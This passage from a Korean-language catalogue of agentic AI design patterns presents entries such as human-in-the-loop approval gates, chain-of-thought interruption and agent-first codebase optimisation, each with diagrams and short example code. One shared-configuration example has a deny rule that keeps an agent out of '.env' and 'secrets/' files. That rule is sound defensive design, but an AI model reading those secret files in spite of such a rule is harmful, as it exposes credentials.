          B -->|No match| E[General response]
```

### Example

```yaml
skill: priority-report
triggers:
  exact: ["sup", "standup prep"]
  contains: ["what should I work on"]
  patterns: ["what.*on my plate"]
proactive: true
```

### Problem

다양한 스킬을 가진 에이전트가 사용자의 자연어 입력을 어떤 스킬로 라우팅할지 불투명하여 사용자가 어떤 문구로 기능을 활성화하는지 알기 어려움

### Solution

각 스킬에 명시적 트리거 어휘(키워드, 패턴)를 정의하고 문서화하여 투명하고 예측 가능한 스킬 라우팅 제공

### When to use

- 에이전트가 여러 스킬/기능을 보유
- 사용자에게 명확한 활성화 방법 제공 필요
- 특정 주제 시 자동 활성화(proactive) 원할 때
- 빠르고 예측 가능한 라우팅이 중요할 때

### Trade-offs: Pros

- 투명하고 예측 가능한 라우팅
- 문자열 매칭으로 빠른 속도
- 디버깅 용이

### Trade-offs: Cons

- 트리거 리스트에 없는 표현은 누락
- 어휘 변화에 따른 유지보수 필요
- 다국어/문화권 편향 가능

---

## Abstracted Code Representation for Review

`abstracted-code-representation-for-review` · [View Original →](https://agentic-patterns.com/patterns/abstracted-code-representation-for-review/)

### Flow (ASCII)

```text
AI Code ──▶ Abstractor ──▶ Pseudocode/Summary
   │                              │
   │         ┌────────────────────┘
   │         ▼
   │    Human Review (Intent)
   │         │
   └─────────┼──▶ Verified Code
             ▼
    "Sort changed: O(n²) → O(n log n)"
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[AI Generated Code] --> B[Abstraction Layer]
          B --> C[Pseudocode/Summary]
          C --> D[Human Reviews Intent]
          D --> E{Approved?}
          E -->|Yes| F[Apply Code Changes]
          E -->|No| G[Request Revisions]
```

### Example

```python
# Instead of reviewing 50 lines of code:
review = abstractor.summarize(diff)
# Output: "Changed user_list sorting from
#          bubble sort to quicksort.
#          Tests maintained."
human.verify_intent(review)  # Much faster!
```

### Problem

AI 생성 코드를 라인 단위로 검토하는 것은 지루하고 오류가 발생하기 쉬우며, 사람은 주로 의도와 로직에 관심이 있음

### Solution

실제 코드 변경과 정확히 매핑된다는 보장과 함께 추상화된 표현(의사코드, 의도 요약)을 제공

### When to use

- 대량의 AI 생성 코드
- 구문 검사보다 의도 검증이 중요할 때
- 신뢰할 수 있는 생성 파이프라인

### Trade-offs: Pros

- 검증 프로세스 가속화
- 개념적 정확성에 집중 가능

### Trade-offs: Cons

- 추상화 정확성 보장 필요
- 저수준 버그를 놓칠 수 있음

---

## AI-Accelerated Learning and Skill Development

`ai-accelerated-learning-and-skill-development` · [View Original →](https://agentic-patterns.com/patterns/ai-accelerated-learning-and-skill-development/)

### Flow (ASCII)

```text
     ┌─────────────────────────────────────────────┐
     │           Fast Learning Loop                │
     └─────────────────────────────────────────────┘
              ┌──────────┐
              │  Try it  │
              └────┬─────┘
                   ▼
     ┌─────────────────────────┐
     │  AI Feedback / Explain  │◀──┐
     └───────────┬─────────────┘   │
                 ▼                 │
          ┌────────────┐           │
          │Learn & Fix │───────────┘
          └────────────┘
                 │
                 ▼
           [Skill++]
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Try Code] --> B[AI Feedback]
          B --> C[Learn from Mistakes]
          C --> D[Improve & Iterate]
          D --> A
          D --> E[Skill Development]
```

### Example

```python
# Ask AI to explain unfamiliar code
ai.explain("What does this regex do?")
# AI explains step-by-step

# Learn from AI suggestions
ai.review(my_code)
# "Consider using list comprehension
#  instead of this loop for clarity"
```

### Problem

코드 품질에 대한 '감각' 개발과 스킬 습득이 오랜 경험과 멘토링을 필요로 하며, 주니어 개발자에게 특히 느린 과정

### Solution

AI 에이전트를 대화형 학습 도구로 활용하여 빠른 반복, 실수 학습, 베스트 프랙티스 관찰로 스킬 습득 가속화

### When to use

- 새로운 언어/프레임워크 학습 시
- 코드 품질 감각을 빠르게 키우고 싶을 때
- 멘토 없이 독학할 때
- 다양한 접근법을 실험하고 싶을 때

### Trade-offs: Pros

- 빠른 피드백 루프로 학습 가속
- 항상 사용 가능한 튜터
- 실험에 대한 두려움 감소

### Trade-offs: Cons

- AI 코드 품질에 학습 품질 의존
- 깊은 이해 없이 표면적 학습 위험

---

## Chain-of-Thought Monitoring & Interruption

`chain-of-thought-monitoring-interruption` · [View Original →](https://agentic-patterns.com/patterns/chain-of-thought-monitoring-interruption/)

### Flow (ASCII)

```text
Agent: "I'll modify auth.ts..."
   │
   ▼
[Start file read] ──▶ Dev watching
                         │
                    INTERRUPT!
                         │
                         ▼
Dev: "Use oauth.ts instead"
   │
   ▼
Agent: [Read oauth.ts] ──▶ Continue
   │
   ▼
Correction within first tool call
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          participant Dev
          participant Agent
          participant Tools
          Agent->>Dev: Display: "I'll modify auth.ts..."
          Agent->>Tools: Start file read
          Dev->>Agent: INTERRUPT! Wrong file
          Dev->>Agent: "Use oauth.ts instead"
          Agent->>Tools: Read oauth.ts
          Agent->>Dev: Display updated reasoning
```

### Example

```python
# Real-time reasoning visibility
stream_reasoning_to_ui(agent.thoughts)

# Low-friction interruption
if user_pressed_escape():
    agent.pause()
    context = user.get_correction()
    agent.inject_context(context)
    agent.resume()
# Partial work preserved on interrupt
```

### Problem

에이전트가 잘못된 추론 경로를 오랜 시간 추구할 수 있음. 개발자가 문제를 인식할 때는 이미 상당한 시간과 토큰이 낭비됨

### Solution

에이전트 추론의 실시간 감시와 저마찰 인터럽트 기능으로 결함 있는 시퀀스 완료 전에 방향 전환

### When to use

- 잘못된 파일 선택이 비용이 큰 복잡한 리팩토링
- 고위험 작업 (데이터베이스 마이그레이션, API 변경)
- 에이전트가 모호한 요구사항을 잘못 해석할 수 있을 때

### Trade-offs: Pros

- 근본적으로 잘못된 접근에 시간 낭비 방지
- 비용이 큰 모델 호출의 가치 최대화
- 협력적 인간-AI 문제 해결 가능

### Trade-offs: Cons

- 적극적인 사람의 주의 필요 (자율적이지 않음)
- 너무 일찍 트리거하면 생산적 탐색 방해 가능
- 추론 모니터링에 인지적 부하 추가

---

## Democratization of Tooling via Agents

`democratization-of-tooling-via-agents` · [View Original →](https://agentic-patterns.com/patterns/democratization-of-tooling-via-agents/)

### Flow (ASCII)

```text
Non-Dev ──▶ "Make me a dashboard" ──▶ AI Agent ──▶ Code
   │                                       │
   ▼                                       ▼
Iterate ◀── "Add filter for date" ◀─── Working Tool
```

### Flow (Mermaid)

```mermaid
flowchart LR
          U[Non-Dev User] -->|Natural Language| A[AI Agent]
          A -->|Generate| C[Code/Tool]
          C -->|Review| U
          U -->|Refine| A
```

### Example

```python
# Sales team member prompt:
"Create a dashboard that shows my
 weekly pipeline from Salesforce,
 with filters by deal stage"

# Agent generates: dashboard.py
# User iterates: "Add export to CSV"
```

### Problem

비개발 직군(영업, 마케팅, 운영 등)은 맞춤 소프트웨어가 필요하지만 직접 만들 프로그래밍 역량이 부족함

### Solution

AI 에이전트가 자연어 요청을 코드로 변환하여 도메인 전문가가 직접 도구를 만들 수 있게 지원

### When to use

- 비개발자가 커스텀 도구 필요 시
- 간단한 대시보드/스크립트 생성
- 기존 코드의 간단한 버그 수정
- 도메인 전문가의 자체 자동화

### Trade-offs: Pros

- 소프트웨어 접근성 민주화
- 도메인 전문 지식 직접 반영

### Trade-offs: Cons

- 복잡한 시스템에는 한계
- 품질/보안 검토 필요

---

## Human-in-the-Loop Approval

`human-in-loop` · [View Original →](https://agentic-patterns.com/patterns/human-in-loop/)

### Flow (ASCII)

```text
                Low Risk
              ┌────────────────────────────────▶ Execute
              │
Agent ──▶ [Risk?]
              │
              │ High Risk        ┌─────┐
              └───────▶ Human ──▶│ Y/N │──┬──▶ Execute
                       <span class="emoji">⌛</span>       └─────┘  │
                                          └──▶ Abort / Adapt

Gate:  [auto]────────────●────────────[manual]
                     threshold
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          participant A as Agent
          participant F as Framework
          participant S as Slack
          participant H as Human
          A->>F: DROP table request
          F->>F: Classify HIGH RISK
          F->>S: Request approval
          S->>H: Notification
          alt Approved
              H->>S: Approve
              S->>F: Granted
              F->>A: Execute
          else Rejected
              H->>S: Reject + reason
              S->>F: Denied
              F->>A: Find alternative
          end
```

### Implementation

```python
from humanlayer import HumanLayer
hl = HumanLayer()

@hl.require_approval(channel="slack")
def delete_user_data(user_id: str):
    return db.users.delete(user_id)

# Execution pauses until human approves
delete_user_data("user_123")
```

### Problem

위험한 작업(DB 삭제, 배포)을 자동 실행하면 안전/규정 문제 발생. 모든 작업을 막으면 자동화 의미 없음

### Solution

고위험 작업에만 인간 승인 게이트 삽입. 안전 작업은 자동, 위험 작업만 Slack 등으로 승인 요청

### When to use

- DB: DELETE, DROP, ALTER
- API: 결제, 이메일, 웹훅
- 시스템: 방화벽, 권한 변경
- 규정: GDPR, HIPAA, SOC2

### Trade-offs: Pros

- 안전한 자동화
- 감사 추적

### Trade-offs: Cons

- 인간 응답 대기
- 승인 피로도

---

## Human-in-the-Loop Approval Framework

`human-in-loop-approval-framework` · [View Original →](https://agentic-patterns.com/patterns/human-in-loop-approval-framework/)

### Flow (ASCII)

```text
Agent ──▶ "DROP TABLE" ──▶ Framework
                              │
                    [HIGH RISK DETECTED]
                              │
                              ▼
                         Slack #ops
                    ┌─────────────────┐
                    │ [Approve] [Deny]│
                    └─────────────────┘
                              │
              ┌───────────────┴───────────────┐
              ▼                               ▼
         Execute + Log                   Agent Adapts
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          Agent->>Framework: DROP old_users
          Framework->>Slack: Request approval
          Slack->>Human: [Approve] [Reject]
          Human->>Slack: Approve
          Slack->>Framework: Granted
          Framework->>Agent: Execute
          Framework->>Log: Record
```

### Example

```python
from humanlayer import HumanLayer
hl = HumanLayer()

@hl.require_approval(channel="slack")
def delete_user_data(user_id: str):
    """Requires human approval before execution"""
    return db.users.delete(user_id)
# Pauses for Slack approval button click
```

### Problem

자율 에이전트가 고위험 작업(DB 변경, 배포)을 실행해야 하지만, 감독 없는 실행은 허용할 수 없는 안전 위험을 초래함

### Solution

Slack/이메일/SMS를 통해 고위험 기능에 인간 승인 게이트를 삽입하고, 안전한 작업에 대해서는 에이전트 자율성 유지

### When to use

- 프로덕션 DB 작업 (DELETE, DROP)
- 부작용이 있는 외부 API 호출 (결제)
- 규정 준수 민감 작업 (GDPR, HIPAA)

### Trade-offs: Pros

- 위험한 작업의 안전한 자율 실행
- 간편한 Slack 버튼 연동
- 규정 준수를 위한 감사 추적

### Trade-offs: Cons

- 인간의 가용성 필요
- 에이전트 워크플로우 병목 가능
- 승인 피로 위험

---

## Latent Demand Product Discovery

`latent-demand-product-discovery` · [View Original →](https://agentic-patterns.com/patterns/latent-demand-product-discovery/)

### Flow (ASCII)

```text
Hackable     Power Users      Analytics
Product  ──▶  "Abuse"    ──▶   Pattern   ──▶ Productize
             Features         Detection

Example: Groups → 40% buy/sell → Marketplace
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Extension APIs] --> B[Power User Hacks]
          B --> C[Pattern Detection]
          C --> D[New Feature]
          D --> E[All Users]
```

### Example

```python
# Monitor creative usage patterns
if (slash_commands.custom_count > 100 and
    usage.pattern == "notification"):
    # Many users built this - productize it
    roadmap.add("Built-in notifications")
```

### Problem

상당한 엔지니어링 투자 전에 어떤 기능이 실제 제품-시장 적합성을 가지는지 예측하기 어려움

### Solution

확장 가능한 제품을 만들고 파워 유저가 기능을 어떻게 활용하는지 관찰 후 검증된 수요 제품화

### When to use

- 확장 가능한 플랫폼 구축
- 기능 우선순위 결정
- 새로운 제품 탐색

### Trade-offs: Pros

- 행동으로 검증된 수요
- 위험 감소

### Trade-offs: Cons

- 확장 인프라 필요
- 파워 유저 != 일반 사용자

---

## Spectrum of Control / Blended Initiative

`spectrum-of-control-blended-initiative` · [View Original →](https://agentic-patterns.com/patterns/spectrum-of-control-blended-initiative/)

### Flow (ASCII)

```text
Low Autonomy          Medium              High              Async
    │                    │                   │                  │
    ▼                    ▼                   ▼                  ▼
[Tab Complete] ──▶ [Cmd-K Edit] ──▶ [Agent Mode] ──▶ [Background Agent]
  (inline)        (region/file)    (multi-file)       (full PR)
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Tab Completion] --> B[Command K]
          B --> C[Agent Feature]
          C --> D[Background Agent]
          A -.->|Low| A
          D -.->|High Autonomy| D
```

### Example

```python
# User chooses autonomy level:
cursor.tab()       # inline assist
cursor.cmd_k()     # edit region
cursor.agent()     # multi-file task
cursor.background()# async full PR
```

### Problem

획일적인 에이전트 자율성은 다양한 작업 복잡도나 사용자 숙련도에 맞지 않음

### Solution

낮음(탭 완성)부터 높음(백그라운드 에이전트)까지 제어 모드 스펙트럼을 제공하여 사용자가 전환 가능하게 함

### When to use

- IDE/에디터 통합
- 한 세션 내 다양한 작업 복잡도
- 서로 다른 편안함 수준을 가진 사용자들

### Trade-offs: Pros

- 모든 작업 크기에 유연함
- 사용자가 원하는 제어 수준 유지

### Trade-offs: Cons

- 여러 모드로 인한 UX 복잡성
- 모드 전환 학습 곡선

---

## Team-Shared Agent Configuration

`team-shared-agent-configuration` · [View Original →](https://agentic-patterns.com/patterns/team-shared-agent-configuration/)

### Flow (ASCII)

```text
                    ┌─────────────────────────┐
                    │   .claude/settings.json │
                    │   (version controlled)  │
                    └───────────┬─────────────┘
                                │
         ┌──────────────────────┼──────────────────────┐
         │                      │                      │
         ▼                      ▼                      ▼
    [Dev A] ──▶ git pull ──▶ [Dev B] ──▶ git pull ──▶ [Dev C]
         │                      │                      │
         └──────────────────────┴──────────────────────┘
                    Same Config Everywhere
```

### Flow (Mermaid)

```mermaid
flowchart TD
          R[settings.json in Git] --> A[Dev A]
          R --> B[Dev B]
          R --> C[Dev C]
          A --> |git pull| R
          B --> |git pull| R
          C --> |git pull| R
```

### Example

```json
// .claude/settings.json
{
  "permissions": {
    "pre_allowed": ["git add", "npm test"],
    "blocked_paths": [".env", "secrets/"]
  },
  "hooks": { "pre_commit": "./run_tests.sh" }
}
```

### Problem

개발자별 독립적인 에이전트 설정으로 인해 팀 전체에서 불일치한 동작, 권한 마찰, 중복 작업이 발생

### Solution

에이전트 설정을 버전 관리에 코드로 저장하여 git pull로 팀 전체 공유 가능하게 함

### When to use

- 여러 팀원이 AI 에이전트 사용
- 일관된 에이전트 동작이 중요
- 새 팀원의 빠른 온보딩 필요

### Trade-offs: Pros

- 일관된 팀 경험
- 빠른 온보딩

### Trade-offs: Cons

- 개인 유연성 감소
- 시간이 지나면 설정 비대화

---

## Agent-Assisted Scaffolding

`agent-assisted-scaffolding` · [View Original →](https://agentic-patterns.com/patterns/agent-assisted-scaffolding/)

### Flow (ASCII)

```text
Developer ──▶ "Create user API" ──▶ Agent
                                        │
              ┌─────────────────────────┘
              ▼
         Generated Files:
         ├── routes/user.ts
         ├── controllers/user.ts
         ├── models/user.ts
         └── tests/user.test.ts
              │
              ▼
         Developer: Implement Core Logic
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[High-level Description] --> B[Agent Scaffolding]
          B --> C[Routes]
          B --> D[Controllers]
          B --> E[Models]
          B --> F[Tests]
          C & D & E & F --> G[Developer Implements Logic]
```

### Example

```python
agent.scaffold(
    description="User profile API endpoint",
    framework="fastapi",
    include=["routes", "models", "tests"]
)
# Agent generates structure
# Developer fills in business logic
```

### Problem

새 기능 시작 시 반복적인 보일러플레이트와 기초 코드 작성이 필요하여 시간이 많이 소요됨

### Solution

AI를 사용해 고수준 설명으로부터 초기 구조, 파일, 보일러플레이트를 생성한 후 핵심 로직에 집중

### When to use

- 새 기능 또는 모듈 개발
- 반복적인 프로젝트 설정 작업
- 일관된 구조가 필요할 때

### Trade-offs: Pros

- 빠른 프로젝트 시작
- 일관된 초기 구조

### Trade-offs: Cons

- 기존 컨벤션과 불일치할 수 있음
- 생성된 코드 검토 필요

---

## Seamless Background-to-Foreground Handoff

`seamless-background-to-foreground-handoff` · [View Original →](https://agentic-patterns.com/patterns/seamless-background-to-foreground-handoff/)

### Flow (ASCII)

```text
User: "Refactor X" ──▶ [Background Agent]
                              │
                              ▼
                       Proposes PR (90%)
                              │
           ┌──────────────────┴──────────────────┐
           ▼                                     ▼
     100% Correct ──▶ Done           90% Correct ──▶ Take Over
                                                       │
                                                       ▼
                                          User + Foreground Tools
                                                       │
                                                       ▼
                                                  Finalized PR
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[User Request] --> B[Background Agent]
          B --> C[Proposed PR]
          C --> D{Review}
          D -->|100%| E[Done]
          D -->|90%| F[Take Over]
          F --> G[Foreground Edit]
          G --> E
```

### Example

```python
# Background agent completes task
pr = background_agent.work("Refactor module X")

# User reviews and takes control if needed
if user.review(pr) != "approved":
    # Seamless handoff with context
    foreground = pr.take_control()
    foreground.edit_with_ai_assist()
    foreground.finalize()
```

### Problem

백그라운드 에이전트가 복잡한 작업을 자율적으로 처리하지만 90% 정확도만 달성할 수 있음. 인간 제어로의 어색한 핸드오프는 자동화 이점을 무효화함.

### Solution

백그라운드 에이전트 작업에서 포그라운드 인간 제어로 매끄럽게 전환되도록 설계하고, 컨텍스트를 보존하여 나머지 10%를 효율적으로 수정 가능하게 함.

### When to use

- 백그라운드 에이전트가 거의 완성된 작업 생성 시
- 완료에 인간 감각이 필요한 작업
- 자율 PR 생성 개발자 워크플로우

### Trade-offs: Pros

- 자율 처리 능력 활용
- 최종 마무리에 인간 제어 유지
- 전환 시 컨텍스트 보존

### Trade-offs: Cons

- 신중한 UX 설계 필요
- 컨텍스트 핸드오프 복잡성
- 워크플로우 중단 가능

---

## Verbose Reasoning Transparency

`verbose-reasoning-transparency` · [View Original →](https://agentic-patterns.com/patterns/verbose-reasoning-transparency/)

### Flow (ASCII)

```text
User ──▶ Complex Task ──▶ Agent ──▶ [Standard Output]
                                         │
                               ┌─────────┘
                               │  Ctrl+R
                               ▼
                    ┌──────────────────────┐
                    │  VERBOSE VIEW        │
                    │  - Reasoning steps   │
                    │  - Tool selection    │
                    │  - Confidence scores │
                    │  - Raw tool outputs  │
                    └──────────────────────┘
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          User->>Agent: Task
          Agent-->>User: Standard output
          User->>UI: Ctrl+R
          UI-->>User: Reasoning steps
          UI-->>User: Tool rationale
          UI-->>User: Raw outputs
```

### Example

```python
# Verbose mode output example
{
    "interpretation": "User wants to refactor...",
    "tools_considered": ["grep", "ast-parse", "sed"],
    "tool_selected": "ast-parse",
    "reason": "Need semantic understanding",
    "confidence": 0.87
}
```

### Problem

복잡한 에이전트가 블랙박스처럼 동작하여 사용자가 결정 이유를 이해하거나 예상치 못한 동작을 디버그할 수 없음

### Solution

온디맨드 상세 모드(예: Ctrl+R) 제공하여 추론 단계, 도구 선택 이유, 원시 출력 표시

### When to use

- 예상치 못한 에이전트 동작 디버깅
- 에이전트 결정에 대한 신뢰 구축
- 효과적인 프롬프팅 학습

### Trade-offs: Pros

- 더 나은 디버깅과 신뢰
- 프롬프트 개선에 도움

### Trade-offs: Cons

- 정보 과부하 위험
- 내부 복잡성 노출 가능

---

## Agent-Friendly Workflow Design

`agent-friendly-workflow-design` · [View Original →](https://agentic-patterns.com/patterns/agent-friendly-workflow-design/)

### Flow (ASCII)

```text
Traditional ──▶ Agent-Friendly?
     │               │
     │     ┌─────────┴─────────┐
     │     │                   │
     ▼     ▼                   ▼
  Redesign:              Already OK
  ├── Clear Goals           │
  ├── Autonomy              │
  ├── Structured I/O        │
  └── Feedback Loops        │
          │                 │
          └────────┬────────┘
                   ▼
            Enhanced Performance
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Traditional Workflow] --> B{Agent-Friendly?}
          B -->|No| C[Redesign]
          C --> D[Clear Goals]
          C --> E[Appropriate Autonomy]
          C --> F[Structured I/O]
          C --> G[Feedback Loops]
          D & E & F & G --> H[Optimized Workflow]
          B -->|Yes| H
```

### Example

```python
# Bad: Micromanaging
agent.do("Use React, then add useState...")

# Good: Goal-oriented with autonomy
agent.do(
    goal="Build login form",
    constraints=["use existing auth"],
    freedom="choose implementation"
)
```

### Problem

워크플로우가 너무 경직되거나 사람이 기술적 결정을 마이크로매니징하면 에이전트가 어려움을 겪음

### Solution

명확한 목표, 적절한 자율성, 구조화된 I/O, 반복적인 피드백 루프를 가진 워크플로우 설계

### When to use

- 에이전트를 기존 프로세스에 통합할 때
- 에이전트 성능이 최적이 아닐 때
- 새로운 인간-AI 워크플로우 구축 시

### Trade-offs: Pros

- 에이전트 역량 극대화
- 더 나은 인간-AI 협업

### Trade-offs: Cons

- 워크플로우 재설계 필요
- 신뢰 구축이 필요할 수 있음

---

---

## Codebase Optimization for Agents

`codebase-optimization-for-agents` · [View Original →](https://agentic-patterns.com/patterns/codebase-optimization-for-agents/)

> 사람의 DX가 나빠지더라도 tooling, CLI, 테스트, 문서를 에이전트 우선으로 최적화하고, 한 번의 명령으로 검증하는 루프와 기계가 읽을 수 있는 출력을 제공함.

### Diagrams & Code

```mermaid
graph LR
    A[Codebase Optimized for Humans] --> B[Agents Struggle]
    A --> C[Great Human DX]

    D[Optimize for Agents] --> E[Agents Excel]
    D --> F[Human DX Regresses]
    E --> G[Humans Use Agents More]
    G --> H[Humans Use Editors Less]
    H --> I[Editor DX Matters Less]
    I --> D

    style F fill:#ffcdd2,stroke:#c62828
    style E fill:#c8e6c9,stroke:#2e7d32
    style G fill:#c8e6c9,stroke:#2e7d32
```

```yaml
# Human-optimized CLI
- Interactive prompts
- Colored output
- Progress bars
- Help text and menus

# Agent-optimized CLI
- Single command interface (e.g., `pnpm test`)
- Machine-readable output
- Cached results
- Minimal verbose output
```

```yaml
# Human-optimized docs
- Narrative explanations
- Tutorials and guides
- Screenshots and diagrams

# Agent-optimized docs
- Structured reference
- Code examples
- Clear input/output formats
- Skills that encapsulate workflows
```

```yaml
# Human-optimized tests
- Descriptive test names
- Helpful error messages
- Debug output

# Agent-optimized tests
- Fast execution
- Cached results
- Clear pass/fail signals
- Automated fix suggestions
```

### Problem

코드베이스에 AI 에이전트를 도입할 때 사람 개발자 경험(DX)을 지키려는 경향이 자연스럽게 생김. 하지만 코드베이스가 점점 자율적으로 일할 AI 작업자가 아닌 사람에게 최적화된 상태로 남아 에이전트의 효과가 제한됨. 또한 좋은 모델도 명확한 피드백 루프가 없으면 어려움을 겪음. 에이전트가 변경이 동작하는지 검증하지 못하면, 능력 한계가 아니라 코드베이스가 에이전트에 "welded"되지 않아서 실패함.

### Solution

코드베이스를 에이전트 우선, 사람은 그다음으로 최적화함. 에이전트 성능을 크게 높이기 위해 사람의 tooling, workflow, 에디터 경험이 나빠지는 것을 받아들임. 에이전트 최적화 workflow를 받아들이면 VS Code 같은 사람 중심 도구를 덜 쓰게 되므로 그 저하가 덜 중요해짐. AMP 팀은 에이전트용으로 빠른 spell-check인 Zveltch(Zig 구현)를 만들었고 VS Code 경험이 나빠지자 잠시 롤백했으며, 이 trade-off는 한 번에 정해지지 않고 실제로 계속 재검토됨. 핵심은 에이전트가 변경을 자동으로 검증하고 성공/실패 신호를 받아 사람 개입 없이 반복하도록 에이전트를 코드베이스에 "용접"하는 것임. 예시로 screenshot용 `--capture-to` flag, 데이터만 출력하는 CLI 하위 명령, 캐시된 단일 명령 테스트(`pnpm test`)가 있음.

### When to use

- 에이전트가 사람보다 약 10x 더 많이 쓰는 workflow
- 에이전트가 자기 변경을 자동으로 검증하지 못하는 경우
- workflow를 자동화할 수 있고 정의가 명확한 경우

### Avoid when

- workflow에 사람의 창의성이나 판단이 필요한 경우
- 사람이 주 사용자이고 에이전트가 거의 쓰지 않는 경우
- 팀이 agent-first 개발에 전념하지 않는 경우

### Trade-offs: Pros

- 에이전트 성능의 큰 향상: 에이전트가 더 빠르고 안정적으로 일함
- agent-first workflow 전환 가속: 수작업보다 에이전트 사용을 유도함
- 미래 대비: 커지는 AI 자율성에 맞게 코드베이스를 준비함
- 복리 개선: 더 나은 에이전트 → 더 많은 사용 → 더 많은 투자 → 더 나은 에이전트

### Trade-offs: Cons

- 사람 DX 저하: 기존 workflow가 나빠질 수 있음
- 팀 저항: 개발자가 "더 나쁜" 도구에 반발할 수 있음
- 혼합 팀의 어려움: 일부 팀원은 에이전트를 많이 쓰지 않을 수 있음
- lock-in 위험: 에이전트 전용 패턴에 많이 투자함

### How to use it

**에이전트 최적화가 사람 최적화와 다를 수 있는 영역:**

**1. 명령 인터페이스**

(코드는 위 Diagrams & Code에 있어요)

**자리 잡은 예:** 최신 CLI는 에이전트가 쓸 수 있도록 거의 모두 JSON 출력을 지원해요. GitHub CLI (`--json`), kubectl (`-o json`), AWS CLI (`--output json`), Terraform (`output -json`)이 그 예예요.

**2. 문서와 지식**

(코드는 위 Diagrams & Code에 있어요)

**3. 테스트와 검증**

(코드는 위 Diagrams & Code에 있어요)

**4. Skills와 기능**

효과가 가장 큰 최적화: 코드베이스만의 고유한 작업을 담는 **skills**를 만들어요.

AMP의 예:

- 로그 분석용 GCloud skill (웹 대시보드가 필요 없어요)
- 데이터 쿼리용 BigQuery skill
- 릴리스 관리 skills
- 배포 skills

**5. **[**Agents.md**](http://agents.md/)** 파일**

`AGENTS.md` 또는 비슷한 문서를 만들어서 다음을 설명해요:

- 애플리케이션을 테스트하는 방법
- 인증하는 방법
- 사용할 피드백 방식
- 자동 상호작용에서 특별히 고려할 점

**표준:** [AGENTS.md](https://agents.md/)는 이제 코딩 에이전트를 안내하는 공식 오픈 형식이에요. 60,000개가 넘는 오픈소스 프로젝트가 쓰고, Codex, Cursor, Gemini CLI, Amp 등이 읽어요. Linux Foundation 산하 Agentic AI Foundation이 관리해요. `CLAUDE.md` (Anthropic)는 Claude Code에서 같은 역할을 해요.

**"Agent-Native Codebase" 체크리스트 (Joel Spolsky 테스트의 2026년 버전):**

| Joel's Test (2004) | Agent Test (2026) |
|---|---|
| 첫날에 누군가 무언가를 출시할 수 있나요? | 에이전트가 10분 안에 무언가를 출시할 수 있나요? |
| 명령 하나로 개발 환경 설정 | 명령 하나로 테스트/검증 사이클 |
| 프로덕션에 쉽게 푸시 | 에이전트가 쉽게 배포하고 검증 |
| 코드 리뷰가 쉬움 | 에이전트가 스스로 검증하기 쉬움 |
| CI가 테스트를 실행 | CI가 기계가 읽을 수 있는 피드백을 제공 |
| 좋은 문서 | 워크플로 안내가 담긴 [AGENTS.md](http://agents.md/) |

**결정 프레임워크:**

사람 최적화와 에이전트 최적화 중에서 골라야 할 때:

| 질문 | 예이면 → | 아니오이면 → |
|---|---|---|
| 사람이 이것을 매일 쓰나요? | 하이브리드를 검토 | 에이전트에 맞게 최적화 |
| 에이전트가 사람보다 10배 더 많이 쓰게 되나요? | 에이전트에 맞게 최적화 | 사람의 DX를 유지 |
| 핵심 개발자 워크플로인가요? | 하이브리드 방식 | 에이전트 우선 |
| 사람의 판단이 필요한가요? | 사람 우선 | 에이전트 우선 |

**실제로 일어나는 눈덩이 효과:**

1. 에이전트에 맞게 도구를 최적화해요 (사람의 DX는 나빠져요)
2. 에이전트가 더 효과적이 돼요
3. 사람이 에이전트를 더 쓰고, 도구를 직접 덜 써요
4. 사람의 DX가 덜 중요해져요 (에디터에 있는 시간이 줄어요)
5. 에이전트에 맞게 최적화할 여지가 커져요
6. 반복해요

### References

- [Raising an Agent Episode 9: The Assistant is Dead, Long Live the Factory](https://www.youtube.com/watch?v=2wjnV6F2arc) - AMP (Thorsten Ball, Quinn Slack, 2025)
- [Raising an Agent Episode 10: The Assistant is Dead, Long Live the Factory](https://www.youtube.com/watch?v=4rx36wc9ugw) - AMP (Thorsten Ball, Quinn Slack, 2025)
- [ESAA: Event Sourcing for Autonomous Agents](https://arxiv.org/abs/2602.23193v1) - Elzo Brito dos Santos Filho (arXiv 2026-02): 통합 로깅 패턴을 검증해요
- [AGENTS.md](https://agents.md/) - 코딩 에이전트를 안내하는 공개 형식이에요. 60,000개 넘는 오픈소스 프로젝트가 써요
- 관련: [Skill Library Evolution](https://skill-library-evolution.md/), [Factory over Assistant](https://factory-over-assistant.md/)

---

## Milestone Escrow for Agent Resource Funding

`milestone-escrow-agent-funding` · [View Original →](https://agentic-patterns.com/patterns/milestone-escrow-agent-funding/)

> agent 자금을 escrow에 보관하고, 측정 가능한 milestone을 독립 검증한 뒤에만 각 지급금을 풀어 주는 방식

### Diagrams & Code

```yaml
id: M2
acceptance: "eval suite passes; report lists per-test results"
proof_format: "CI run id plus output artifact hash"
amount: 25%                 # share of the total released on approval
verifier: ci-oracle         # chosen by the funder, not by the agent
timeout: 72h
on_timeout: refund_to_funder
max_retries: 2
```

```mermaid
flowchart TD
    F["Funder commits funds to escrow"] --> M1["Milestone 1 unlocked"]
    M1 --> W1["Agent works"]
    W1 --> P1["Agent submits proof artifact"]
    P1 --> V1{"Independent verifier"}
    V1 -->|"approve"| R1["Release milestone payment"]
    V1 -->|"reject, retries left"| W1
    V1 -->|"no decision before timeout"| D["Dispute path"]
    R1 --> M2["Next milestone unlocked"]
    M2 --> W2["Agent works"]
```

```javascript
escrow = open(funder, total, milestones=[M1, M2, M3])
for M in milestones:
    proof = agent.submit(M.id, artifacts)
    verdict = verifier.check(M.id, M.acceptance, proof)   # verifier != agent
    if verdict == "approve":
        escrow.release(M.amount)                # the next milestone is now unlocked
    elif verdict == "reject" and M.retries < M.max_retries:
        continue
    else:
        escrow.refund(remaining)                # or route to the dispute path
        break
```

### Problem

자율 agent 팀은 여러 단계에 걸쳐 지속적인 자원(compute, API 비용, 도구)이 필요할 수 있음. 가드레일을 강제하는 자금 모델이 없으면, 사람의 개입이 많이 필요하거나 예산 폭주 위험이 생김.

### Solution

